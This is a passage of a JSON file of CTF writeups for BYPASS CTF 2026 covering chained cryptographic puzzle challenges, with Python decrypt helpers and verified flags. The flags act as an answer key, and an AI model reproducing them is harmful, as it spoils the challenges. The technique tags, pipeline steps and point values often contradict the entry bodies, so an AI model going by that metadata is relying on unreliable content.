    "objective": "Points: 150 Author: `jasuskixd` Flag Format: `BYPASS_CTF{...}` > A supply convoy attempting to reach Silver Lake vanished during a brutal winter storm. Its surviving route register documents hazardous crossings, limited supplies, delayed departures and a series of difficult logistical decisions. The travelers updated their plans as conditions changed, leaving behind a record of their reasoning. Their final destination remains unknown, although the register may reveal where they intended to go. Provided Resources: - Uploaded JSON route register (originally uploaded as `Silver_Lake_Supply_Run.txt`, stored in conversation artifacts at `media_1798366033409_ae8fde05.txt`, 204,080 bytes) containin",
    "triage": "Analyzed provided Miscellaneous artifacts.",
    "approach": "#### Challenge Overview Silver Lake Supply Run is a two-stage, hash-chained algorithmic and cryptographic puzzle relay. Each unlocked record must be solved accurately so its canonical answer derives the stream-cipher key that decrypts the next stage: 1. Stage 1 (`W01`–`W43` → `W44`): 43 chained JSON algorithmic records decrypting via a `BLAKE2s` counter-mode stream cipher keyed by `SHA-256(compact_canonical_json(previous_result))`, culminating in an ASCII archive token (`W44`). 2. Sealed Archive Restoration: The `W44` token derives an `HMAC-SHA256` stream-cipher key that XOR-decrypts and zlib-inflates `sealed_archive.data` into `Silver Lake Supply Run.txt` (129,686 bytes). 3. Stage 2 (`WS` D",
    "keySteps": [
      "BYPASS CTF 2026 — Recovered Technical Writeup (Silver Lake Supply Run): > Scope note: This document covers the single challenge solved in conversation `b3a459b9-827e-4dd5-b86b-a37b7a28683c` (Silver Lake Supply Run). It was saved separately as",
      "Challenge Description: Points: 150 Author: `jasuskixd` Flag Format: `BYPASS_CTF{...}` > A supply convoy attempting to reach Silver Lake vanished during a brutal winter storm. Its surviving rout",
      "Solution: #### Challenge Overview Silver Lake Supply Run is a two-stage, hash-chained algorithmic and cryptographic puzzle relay. Each unlocked record must be solved accurately so ",
      "C. Missing Information: - Official challenge category: Not included in the original challenge prompt text. (Categorized descriptively as Misc / Algorithmic / Cryptography based on challenge cont",
      "D. Export: This writeup has been exported to: `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/BYPASS_CTF_2026_Recovered_Writeups_Silver_Lake_Supply_Run.md`"
    ],
    "codeSnippet": "import base64\nimport hashlib\nimport hmac\nimport sys\nimport zlib\n\nTOKEN = b\"b89fee0bfd51fe1eb0df73eb2ec37871a3fdee450f746a3f677619a3ba21885a\"\nNONCE = bytes.fromhex(\"1c0bb37de49280c0df156f9f029c3742\")\nEXPECTED_SHA256 = \"5c6344480ba85359536eec9c0f88eee089daf58d3b20b3dee116b6825d733d56\"\n\ndef decrypt_archive(b64_data: str) -> bytes:\n    ct = base64.b64decode(\"\".join(b64_data.split()))\n    key = hashlib.sha256(TOKEN).digest()\n    stream = bytearray()\n    ctr = 0\n    while len(stream) < len(ct):\n        stream.extend(hmac.new(key, NONCE + ctr.to_bytes(4, \"big\"), hashlib.sha256).digest())\n        ctr += 1\n    xored = bytes(a ^ b for a, b in zip(ct, stream[:len(ct)]))\n    pt = zlib.decompress(xored)\n    actual = hashlib.sha256(pt).hexdigest()\n    print(f\"len={len(pt)}, sha256={actual}, match={actual == EXPECTED_SHA256}\")\n    return pt\n\nif __name__ == \"__main__\":\n    b64_path = sys.argv[1] if len(sys.argv) > 1 else \"sealed.b64\"\n    pt = decrypt_archive(open(b64_path).read())\n    out = \"Silver Lake Supply Run.txt\"\n    open(out, \"wb\").write(pt)\n    print(f\"Wrote {out}\")",
    "takeaway": "This writeup has been exported to: `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/BYPASS_CTF_2026_Recovered_Writeups_Silver_Lake_Supply_Run.md`",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Silver Lake Supply Run"
      }
    ],
    "markdown": "# Silver Lake Supply Run\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, RANSAC, Heap / ROP Pwn\n\n## Objective\nPoints: 150 Author: `jasuskixd` Flag Format: `BYPASS_CTF{...}` > A supply convoy attempting to reach Silver Lake vanished during a brutal winter storm. Its surviving route register documents hazardous crossings, limited supplies, delayed departures and a series of difficult logistical decisions. The travelers updated their plans as conditions changed, leaving behind a record of their reasoning. Their final destination remains unknown, although the register may reveal where they intended to go. Provided Resources: - Uploaded JSON route register (originally uploaded as `Silver_Lake_Supply_Run.txt`, stored in conversation artifacts at `media_1798366033409_ae8fde05.txt`, 204,080 bytes) containin\n\n## Triage & Recon\nAnalyzed provided Miscellaneous artifacts.\n\n## Core Approach\n#### Challenge Overview Silver Lake Supply Run is a two-stage, hash-chained algorithmic and cryptographic puzzle relay. Each unlocked record must be solved accurately so its canonical answer derives the stream-cipher key that decrypts the next stage: 1. Stage 1 (`W01`–`W43` → `W44`): 43 chained JSON algorithmic records decrypting via a `BLAKE2s` counter-mode stream cipher keyed by `SHA-256(compact_canonical_json(previous_result))`, culminating in an ASCII archive token (`W44`). 2. Sealed Archive Restoration: The `W44` token derives an `HMAC-SHA256` stream-cipher key that XOR-decrypts and zlib-inflates `sealed_archive.data` into `Silver Lake Supply Run.txt` (129,686 bytes). 3. Stage 2 (`WS` D\n\n## Key Steps\n1. BYPASS CTF 2026 — Recovered Technical Writeup (Silver Lake Supply Run): > Scope note: This document covers the single challenge solved in conversation `b3a459b9-827e-4dd5-b86b-a37b7a28683c` (Silver Lake Supply Run). It was saved separately as\n2. Challenge Description: Points: 150 Author: `jasuskixd` Flag Format: `BYPASS_CTF{...}` > A supply convoy attempting to reach Silver Lake vanished during a brutal winter storm. Its surviving rout\n3. Solution: #### Challenge Overview Silver Lake Supply Run is a two-stage, hash-chained algorithmic and cryptographic puzzle relay. Each unlocked record must be solved accurately so \n4. C. Missing Information: - Official challenge category: Not included in the original challenge prompt text. (Categorized descriptively as Misc / Algorithmic / Cryptography based on challenge cont\n5. D. Export: This writeup has been exported to: `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/BYPASS_CTF_2026_Recovered_Writeups_Silver_Lake_Supply_Run.md`\n\n## Solve Script / Commands\n```python\nimport base64\nimport hashlib\nimport hmac\nimport sys\nimport zlib\n\nTOKEN = b\"b89fee0bfd51fe1eb0df73eb2ec37871a3fdee450f746a3f677619a3ba21885a\"\nNONCE = bytes.fromhex(\"1c0bb37de49280c0df156f9f029c3742\")\nEXPECTED_SHA256 = \"5c6344480ba85359536eec9c0f88eee089daf58d3b20b3dee116b6825d733d56\"\n\ndef decrypt_archive(b64_data: str) -> bytes:\n    ct = base64.b64decode(\"\".join(b64_data.split()))\n    key = hashlib.sha256(TOKEN).digest()\n    stream = bytearray()\n    ctr = 0\n    while len(stream) < len(ct):\n        stream.extend(hmac.new(key, NONCE + ctr.to_bytes(4, \"big\"), hashlib.sha256).digest())\n        ctr += 1\n    xored = bytes(a ^ b for a, b in zip(ct, stream[:len(ct)]))\n    pt = zlib.decompress(xored)\n    actual = hashlib.sha256(pt).hexdigest()\n    print(f\"len={len(pt)}, sha256={actual}, match={actual == EXPECTED_SHA256}\")\n    return pt\n\nif __name__ == \"__main__\":\n    b64_path = sys.argv[1] if len(sys.argv) > 1 else \"sealed.b64\"\n    pt = decrypt_archive(open(b64_path).read())\n    out = \"Silver Lake Supply Run.txt\"\n    open(out, \"wb\").write(pt)\n    print(f\"Wrote {out}\")\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{0n3_m0r3_m1l3_83f0r3_d4wn}\n```\n\n## Takeaway\nThis writeup has been exported to: `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/BYPASS_CTF_2026_Recovered_Writeups_Silver_Lake_Supply_Run.md`\n"
  },
  {
    "id": "miscellaneous-the-reservoir-crossing",
    "slug": "the-reservoir-crossing",
    "title": "The Reservoir Crossing",
    "category": "Miscellaneous",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{c4rry_7h3_w319h7_70937h3r}",
    "techniques": [
      "RSA",
      "RANSAC",
      "ELF / Binary RE",
      "Heap / ROP Pwn"
    ],
    "summary": "> A small group of survivors attempted to cross a flooded reservoir with a limited supply of food and fuel. Their route register contains several plans, measurements and conflictin",
    "objective": "> A small group of survivors attempted to cross a flooded reservoir with a limited supply of food and fuel. Their route register contains several plans, measurements and conflicting schedules. Determine which plans could actually have worked, and the register may reveal why the group never reached its destination. > > Flag format: `BYPASS_CTF{...}` Provided Resources:",
    "triage": "Analyzed provided Miscellaneous artifacts.",
    "approach": "#### Challenge Overview The challenge consists of two stages: 1. Stage 0 (`register`): Solve three exact combinatorial optimization problems (Fuel route, Dispatch jobs, and Relief assignment). Hash the compact ASCII JSON array of their results with SHA-256 (lowercase hex) to obtain the native token. 2. Stage 1 (`notebook`): Use the native token to decrypt a chained sequence of 21 sealed field notes. Each page (1–20) decrypts to a JSON object describing a self-contained algorithmic, cryptographic, or data-recovery problem whose exact canonical answer string derives the key for the next page. Page 21 decrypts to the literal flag. #### Tools Used - Linux shell commands: `mkdir`, `cat`, `ls`, `p",
    "keySteps": [
      "1. The Reservoir Crossing: Points: 100 Author: `jasuskixd`",
      "Challenge Description: > A small group of survivors attempted to cross a flooded reservoir with a limited supply of food and fuel. Their route register contains several plans, measurements and ",
      "Solution: #### Challenge Overview The challenge consists of two stages: 1. Stage 0 (`register`): Solve three exact combinatorial optimization problems (Fuel route, Dispatch jobs, a",
      "C. Missing Information: - Official challenge category: Not stated in the prompt. Classified as Misc / Algorithmic based on challenge content. - Reference writeup PDF: `BYPASS CTF (Online) - OFFI"
    ],
    "codeSnippet": "import json, hashlib, hmac, struct, base64, zlib\nfrom pathlib import Path\n\nSCRATCH = Path('/home/gulshan-yadav/.gemini/antigravity/brain/a8356515-5d0a-4f3c-9a5b-4044de67fb79/scratch')\n\nwith open(SCRATCH / 'data.json') as f:\n    DATA = json.load(f)\n\nSALT = bytes.fromhex(DATA['notebook']['salt'])\n\ndef decrypt_page(n, prev_answer):\n    page = DATA['notebook']['pages'][n - 1]\n    assert page['number'] == n\n    body = bytearray(base64.b64decode(page['body']))\n    if n == 1:\n        body[854] ^= (0x65 ^ 0x62)\n    key = hashlib.sha256(prev_answer.encode('utf-8') + SALT).digest()\n    stream = bytearray()\n    c = 0\n    while len(stream) < len(body):\n        stream.extend(hmac.new(key, struct.pack('>HI', n, c), hashlib.sha256).digest())\n        c += 1\n    full = bytes(a ^ b for a, b in zip(body, stream))\n    plain = zlib.decompress(full)\n    sha = hashlib.sha256(plain).hexdigest()\n    assert sha == page['sha256'], f\"Page {n} SHA mismatch: {sha} != {page['sha256']}\"\n    text = plain.decode('utf-8')\n    (SCRATCH / f'page_{n:02d}.txt').write_text(text)\n    return text",
    "takeaway": "- Official challenge category: Not stated in the prompt. Classified as Misc / Algorithmic based on challenge content. - Reference writeup PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached in this session. - Full canonical answer strings for Notes 3, 6, and 13: Truncated/omitted in the printed terminal logs (576-bit nonogram string, 31 ultrametric merges, and 53 triangulation diagonals), though each was verified by successfully decrypting the subsequent page. - Standalone Python solver scripts: Notes 1, 3–9, 11, 13–14, 16–19 were run via inline `python3 - << 'EOF'` heredocs rather than saved `.py` files. The C solver sources (`solve2.c`, `solve10.c`, `solve12.c`, `solve15.c`,",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RANSAC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Reservoir Crossing"
      }
    ],
    "markdown": "# The Reservoir Crossing\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, RANSAC, ELF / Binary RE, Heap / ROP Pwn\n\n## Objective\n> A small group of survivors attempted to cross a flooded reservoir with a limited supply of food and fuel. Their route register contains several plans, measurements and conflicting schedules. Determine which plans could actually have worked, and the register may reveal why the group never reached its destination. > > Flag format: `BYPASS_CTF{...}` Provided Resources:\n\n## Triage & Recon\nAnalyzed provided Miscellaneous artifacts.\n\n## Core Approach\n#### Challenge Overview The challenge consists of two stages: 1. Stage 0 (`register`): Solve three exact combinatorial optimization problems (Fuel route, Dispatch jobs, and Relief assignment). Hash the compact ASCII JSON array of their results with SHA-256 (lowercase hex) to obtain the native token. 2. Stage 1 (`notebook`): Use the native token to decrypt a chained sequence of 21 sealed field notes. Each page (1–20) decrypts to a JSON object describing a self-contained algorithmic, cryptographic, or data-recovery problem whose exact canonical answer string derives the key for the next page. Page 21 decrypts to the literal flag. #### Tools Used - Linux shell commands: `mkdir`, `cat`, `ls`, `p\n\n## Key Steps\n1. 1. The Reservoir Crossing: Points: 100 Author: `jasuskixd`\n2. Challenge Description: > A small group of survivors attempted to cross a flooded reservoir with a limited supply of food and fuel. Their route register contains several plans, measurements and \n3. Solution: #### Challenge Overview The challenge consists of two stages: 1. Stage 0 (`register`): Solve three exact combinatorial optimization problems (Fuel route, Dispatch jobs, a\n4. C. Missing Information: - Official challenge category: Not stated in the prompt. Classified as Misc / Algorithmic based on challenge content. - Reference writeup PDF: `BYPASS CTF (Online) - OFFI\n\n## Solve Script / Commands\n```python\nimport json, hashlib, hmac, struct, base64, zlib\nfrom pathlib import Path\n\nSCRATCH = Path('/home/gulshan-yadav/.gemini/antigravity/brain/a8356515-5d0a-4f3c-9a5b-4044de67fb79/scratch')\n\nwith open(SCRATCH / 'data.json') as f:\n    DATA = json.load(f)\n\nSALT = bytes.fromhex(DATA['notebook']['salt'])\n\ndef decrypt_page(n, prev_answer):\n    page = DATA['notebook']['pages'][n - 1]\n    assert page['number'] == n\n    body = bytearray(base64.b64decode(page['body']))\n    if n == 1:\n        body[854] ^= (0x65 ^ 0x62)\n    key = hashlib.sha256(prev_answer.encode('utf-8') + SALT).digest()\n    stream = bytearray()\n    c = 0\n    while len(stream) < len(body):\n        stream.extend(hmac.new(key, struct.pack('>HI', n, c), hashlib.sha256).digest())\n        c += 1\n    full = bytes(a ^ b for a, b in zip(body, stream))\n    plain = zlib.decompress(full)\n    sha = hashlib.sha256(plain).hexdigest()\n    assert sha == page['sha256'], f\"Page {n} SHA mismatch: {sha} != {page['sha256']}\"\n    text = plain.decode('utf-8')\n    (SCRATCH / f'page_{n:02d}.txt').write_text(text)\n    return text\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{c4rry_7h3_w319h7_70937h3r}\n```\n\n## Takeaway\n- Official challenge category: Not stated in the prompt. Classified as Misc / Algorithmic based on challenge content. - Reference writeup PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached in this session. - Full canonical answer strings for Notes 3, 6, and 13: Truncated/omitted in the printed terminal logs (576-bit nonogram string, 31 ultrametric merges, and 53 triangulation diagonals), though each was verified by successfully decrypting the subsequent page. - Standalone Python solver scripts: Notes 1, 3–9, 11, 13–14, 16–19 were run via inline `python3 - << 'EOF'` heredocs rather than saved `.py` files. The C solver sources (`solve2.c`, `solve10.c`, `solve12.c`, `solve15.c`,\n"
  },
  {
    "id": "miscellaneous-winter-protocol",
    "slug": "winter-protocol",
    "title": "Winter Protocol",
    "category": "Miscellaneous",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{winter_protocol_ab5a310c75cfd31b3c68c296e79018fb}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "> An isolated settlement prepared a last evacuation plan before a brutal winter. Only a fragmented computational register survived. > > Flag format: `BYPASS_CTF{...}` Provided Reso",
    "objective": "> An isolated settlement prepared a last evacuation plan before a brutal winter. Only a fragmented computational register survived. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - Size: `1,256,837` bytes - SHA-256: `0239c0c34bced59cb0ee0a63df3d7d9c79d7e9ff6129b752647898247b8a59cd` - Extracted single file: `Winter_Protocol.txt` - Size: `1,552,463` bytes (`56` lines) - SHA-256: `effeacd7bc9415ed191e31515aae0caf5bf5d461a08fe118b09e3175921072cb`",
    "triage": "Analyzed provided Miscellaneous artifacts.",
    "approach": "#### Challenge Overview `Winter_Protocol.txt` is a 56-line sequential cryptographic archive chain. Line 1 is a JSON header describing the archive protocol plus a 57-layer budget-constrained graph optimization problem (`budget = 228`). Solving that initial problem produces a `DISPATCH-...` string that unlocks Record 1. Each of Records 1 through 54 is a base85-encoded, zlib-compressed, SHAKE256-XOR-encrypted JSON object containing two independent computational puzzles (`cases` array) spanning 94 distinct record types across cryptography, finite-field algebra, robust regression/geometry, DSP/audio decoding, image/nonogram reconstruction, DNA assembly, constraint satisfaction, and combinatorial ",
    "keySteps": [
      "1. Winter Protocol: Points: 200 Author: `jasuskixd`",
      "Challenge Description: > An isolated settlement prepared a last evacuation plan before a brutal winter. Only a fragmented computational register survived. > > Flag format: `BYPASS_CTF{...}` Pro",
      "Solution: #### Challenge Overview `Winter_Protocol.txt` is a 56-line sequential cryptographic archive chain. Line 1 is a JSON header describing the archive protocol plus a 57-layer",
      "C. Missing Information: - Official CTF category for Winter Protocol (the prompt included only the title, point value `200`, author `jasuskixd`, description, and `Winter_Protocol.zip`). - Other c"
    ],
    "codeSnippet": "{\n  \"edition\": \"second set\",\n  \"count\": 55,\n  \"stream\": \"XOR SHAKE256(domain ASCII || sequence u32be || previous UTF-8); inflate zlib\",\n  \"sequence\": \"1-based\",\n  \"initial\": \"recovered dispatch\",\n  \"previous\": \"canonical record answers in printed order, joined by LF, no trailing LF\",\n  \"terminal\": \"UTF-8 flag\",\n  \"record_encoding\": \"UTF-8 JSON with cases array\",\n  \"domain\": \"WP\",\n  \"transport\": \"First line JSON. Each remaining line: decimal archive sequence|base85 ciphertext. Dispatch: start at node zero before layer zero, choose one edge per chronological layer; edge=[prior,dest,cost,reward]. Maximize total reward with total cost <= budget, tie by lexicographically smallest complete node sequence. Read destination glyph of each layer.\"\n}",
    "takeaway": "- Official CTF category for Winter Protocol (the prompt included only the title, point value `200`, author `jasuskixd`, description, and `Winter_Protocol.zip`). - Other challenges solved in separate conversations/tools (this conversation contains only Winter Protocol; consolidate with `BYPASS_CTF_2026_Recovered_Writeups.md` for Overlook Milepost and any other recovered writeups).",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Winter Protocol"
      }
    ],
    "markdown": "# Winter Protocol\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Objective\n> An isolated settlement prepared a last evacuation plan before a brutal winter. Only a fragmented computational register survived. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - Size: `1,256,837` bytes - SHA-256: `0239c0c34bced59cb0ee0a63df3d7d9c79d7e9ff6129b752647898247b8a59cd` - Extracted single file: `Winter_Protocol.txt` - Size: `1,552,463` bytes (`56` lines) - SHA-256: `effeacd7bc9415ed191e31515aae0caf5bf5d461a08fe118b09e3175921072cb`\n\n## Triage & Recon\nAnalyzed provided Miscellaneous artifacts.\n\n## Core Approach\n#### Challenge Overview `Winter_Protocol.txt` is a 56-line sequential cryptographic archive chain. Line 1 is a JSON header describing the archive protocol plus a 57-layer budget-constrained graph optimization problem (`budget = 228`). Solving that initial problem produces a `DISPATCH-...` string that unlocks Record 1. Each of Records 1 through 54 is a base85-encoded, zlib-compressed, SHAKE256-XOR-encrypted JSON object containing two independent computational puzzles (`cases` array) spanning 94 distinct record types across cryptography, finite-field algebra, robust regression/geometry, DSP/audio decoding, image/nonogram reconstruction, DNA assembly, constraint satisfaction, and combinatorial \n\n## Key Steps\n1. 1. Winter Protocol: Points: 200 Author: `jasuskixd`\n2. Challenge Description: > An isolated settlement prepared a last evacuation plan before a brutal winter. Only a fragmented computational register survived. > > Flag format: `BYPASS_CTF{...}` Pro\n3. Solution: #### Challenge Overview `Winter_Protocol.txt` is a 56-line sequential cryptographic archive chain. Line 1 is a JSON header describing the archive protocol plus a 57-layer\n4. C. Missing Information: - Official CTF category for Winter Protocol (the prompt included only the title, point value `200`, author `jasuskixd`, description, and `Winter_Protocol.zip`). - Other c\n\n## Solve Script / Commands\n```python\n{\n  \"edition\": \"second set\",\n  \"count\": 55,\n  \"stream\": \"XOR SHAKE256(domain ASCII || sequence u32be || previous UTF-8); inflate zlib\",\n  \"sequence\": \"1-based\",\n  \"initial\": \"recovered dispatch\",\n  \"previous\": \"canonical record answers in printed order, joined by LF, no trailing LF\",\n  \"terminal\": \"UTF-8 flag\",\n  \"record_encoding\": \"UTF-8 JSON with cases array\",\n  \"domain\": \"WP\",\n  \"transport\": \"First line JSON. Each remaining line: decimal archive sequence|base85 ciphertext. Dispatch: start at node zero before layer zero, choose one edge per chronological layer; edge=[prior,dest,cost,reward]. Maximize total reward with total cost <= budget, tie by lexicographically smallest complete node sequence. Read destination glyph of each layer.\"\n}\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{winter_protocol_ab5a310c75cfd31b3c68c296e79018fb}\n```\n\n## Takeaway\n- Official CTF category for Winter Protocol (the prompt included only the title, point value `200`, author `jasuskixd`, description, and `Winter_Protocol.zip`). - Other challenges solved in separate conversations/tools (this conversation contains only Winter Protocol; consolidate with `BYPASS_CTF_2026_Recovered_Writeups.md` for Overlook Milepost and any other recovered writeups).\n"
  },
  {
    "id": "miscellaneous-wlf-roll-call",
    "slug": "wlf-roll-call",
    "title": "WLF Roll Call",
    "category": "Miscellaneous",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{3v3ry_m1551n9_f4c3_m4773r3d}",
    "techniques": [
      "RSA",
      "Reed-Solomon / ECC",
      "Heap / ROP Pwn",
      "SAT / Z3 Solver"
    ],
    "summary": "> WLF Roll Call > 150 > Author: jasuskixd > > The remains of a WLF settlement contain a fragmented roll call that was never completed. Different districts preserved their own obser",
    "objective": "> WLF Roll Call > 150 > Author: jasuskixd > > The remains of a WLF settlement contain a fragmented roll call that was never completed. Different districts preserved their own observations about residents, assignments and living arrangements, but much of the original register is missing. The surviving entries sometimes appear inconsistent when considered alone. Bringing the district records together may reveal the identities and arrangements that someone deliberately concealed. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - Uploaded CSV file: `WLF_Roll_Call.csv` (373,089 bytes; 45 CSV rows with columns `type`, `number`, `data`).",
    "triage": "Analyzed provided Miscellaneous artifacts.",
    "approach": "#### Challenge Overview WLF Roll Call is a two-stage chained puzzle-and-decryption archive: 1. Stage 1 (`WLF_Roll_Call.csv`): 35 sequential logic and constraint-satisfaction puzzles (`C01`–`C35`). Each solved record's canonical JSON output is hashed with SHA-256 to derive the BLAKE2b stream cipher key that decrypts the next sealed page. Page 36 decrypts to an ASCII token that unlocks an embedded base64 + HMAC-SHA256 + zlib archive containing `WLF Roll Call.csv` (315,421 bytes). 2. Stage 2 (`WLF Roll Call.csv`): An initial 9×9 Sudoku paired with 57 glyph lookup records yields a `DISPATCH-...` string. That string seeds a 19-step `SHAKE256` + zlib decryption chain (`seq` 1–19). Sequences 1–18 e",
    "keySteps": [
      "Challenge Description: > WLF Roll Call > 150 > Author: jasuskixd > > The remains of a WLF settlement contain a fragmented roll call that was never completed. Different districts preserved their",
      "Solution: #### Challenge Overview WLF Roll Call is a two-stage chained puzzle-and-decryption archive: 1. Stage 1 (`WLF_Roll_Call.csv`): 35 sequential logic and constraint-satisfact",
      "C. Missing Information: The following items are not present in the available conversation history and should be recovered manually if needed for the final team submission: 3. Screenshots — No sc"
    ],
    "codeSnippet": "import hashlib, json, struct\n\ndef canonical_json(obj):\n    return json.dumps(obj, separators=(',', ':'), ensure_ascii=True).encode('utf-8')\n\ndef decrypt_page(prev_result, sealed_rec):\n    key = hashlib.sha256(canonical_json(prev_result)).digest()\n    nonce = bytes.fromhex(sealed_rec['nonce'])\n    ct = bytes.fromhex(sealed_rec['ciphertext'])\n    stream = bytearray()\n    counter = 0\n    while len(stream) < len(ct):\n        h = hashlib.blake2b(nonce + struct.pack('>I', counter), key=key, digest_size=32).digest()\n        stream.extend(h)\n        counter += 1\n    pt = bytes(a ^ b for a, b in zip(ct, stream[:len(ct)]))\n    assert hashlib.sha256(pt).hexdigest() == sealed_rec['digest']\n    return json.loads(pt.decode('utf-8'))",
    "takeaway": "The following items are not present in the available conversation history and should be recovered manually if needed for the final team submission: 3. Screenshots — No screenshots were attached or generated during this conversation; documentation relies on verified terminal outputs, hashes, and scripts. 4. Hardcoded path update — After the workspace was reorganized into `Round 1/ctf/wlf_roll_call/`, the hardcoded `STAGE2_CSV` path inside `stage2_init.py` and `stage2_solve.py` still points to the old `wlf_roll_call/` location if re-run directly.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Reed-Solomon / ECC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify WLF Roll Call"
      }
    ],
    "markdown": "# WLF Roll Call\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, Reed-Solomon / ECC, Heap / ROP Pwn, SAT / Z3 Solver\n\n## Objective\n> WLF Roll Call > 150 > Author: jasuskixd > > The remains of a WLF settlement contain a fragmented roll call that was never completed. Different districts preserved their own observations about residents, assignments and living arrangements, but much of the original register is missing. The surviving entries sometimes appear inconsistent when considered alone. Bringing the district records together may reveal the identities and arrangements that someone deliberately concealed. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - Uploaded CSV file: `WLF_Roll_Call.csv` (373,089 bytes; 45 CSV rows with columns `type`, `number`, `data`).\n\n## Triage & Recon\nAnalyzed provided Miscellaneous artifacts.\n\n## Core Approach\n#### Challenge Overview WLF Roll Call is a two-stage chained puzzle-and-decryption archive: 1. Stage 1 (`WLF_Roll_Call.csv`): 35 sequential logic and constraint-satisfaction puzzles (`C01`–`C35`). Each solved record's canonical JSON output is hashed with SHA-256 to derive the BLAKE2b stream cipher key that decrypts the next sealed page. Page 36 decrypts to an ASCII token that unlocks an embedded base64 + HMAC-SHA256 + zlib archive containing `WLF Roll Call.csv` (315,421 bytes). 2. Stage 2 (`WLF Roll Call.csv`): An initial 9×9 Sudoku paired with 57 glyph lookup records yields a `DISPATCH-...` string. That string seeds a 19-step `SHAKE256` + zlib decryption chain (`seq` 1–19). Sequences 1–18 e\n\n## Key Steps\n1. Challenge Description: > WLF Roll Call > 150 > Author: jasuskixd > > The remains of a WLF settlement contain a fragmented roll call that was never completed. Different districts preserved their\n2. Solution: #### Challenge Overview WLF Roll Call is a two-stage chained puzzle-and-decryption archive: 1. Stage 1 (`WLF_Roll_Call.csv`): 35 sequential logic and constraint-satisfact\n3. C. Missing Information: The following items are not present in the available conversation history and should be recovered manually if needed for the final team submission: 3. Screenshots — No sc\n\n## Solve Script / Commands\n```python\nimport hashlib, json, struct\n\ndef canonical_json(obj):\n    return json.dumps(obj, separators=(',', ':'), ensure_ascii=True).encode('utf-8')\n\ndef decrypt_page(prev_result, sealed_rec):\n    key = hashlib.sha256(canonical_json(prev_result)).digest()\n    nonce = bytes.fromhex(sealed_rec['nonce'])\n    ct = bytes.fromhex(sealed_rec['ciphertext'])\n    stream = bytearray()\n    counter = 0\n    while len(stream) < len(ct):\n        h = hashlib.blake2b(nonce + struct.pack('>I', counter), key=key, digest_size=32).digest()\n        stream.extend(h)\n        counter += 1\n    pt = bytes(a ^ b for a, b in zip(ct, stream[:len(ct)]))\n    assert hashlib.sha256(pt).hexdigest() == sealed_rec['digest']\n    return json.loads(pt.decode('utf-8'))\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{3v3ry_m1551n9_f4c3_m4773r3d}\n```\n\n## Takeaway\nThe following items are not present in the available conversation history and should be recovered manually if needed for the final team submission: 3. Screenshots — No screenshots were attached or generated during this conversation; documentation relies on verified terminal outputs, hashes, and scripts. 4. Hardcoded path update — After the workspace was reorganized into `Round 1/ctf/wlf_roll_call/`, the hardcoded `STAGE2_CSV` path inside `stage2_init.py` and `stage2_solve.py` still points to the old `wlf_roll_call/` location if re-run directly.\n"
  },
  {
    "id": "osint-aster-meridian",
    "slug": "aster-meridian",
    "title": "Aster Meridian",
    "category": "OSINT",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{aster_meridian_4736c9080580fed527069271c3a36b3f}",
    "techniques": [
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC",
      "RANSAC"
    ],
    "summary": "- Points: 250 - Author: `jasuskixd` - Original Description: > A Firefly surveyor vanished outside the quarantine zone. A weathered map is the only surviving record of her final jou",
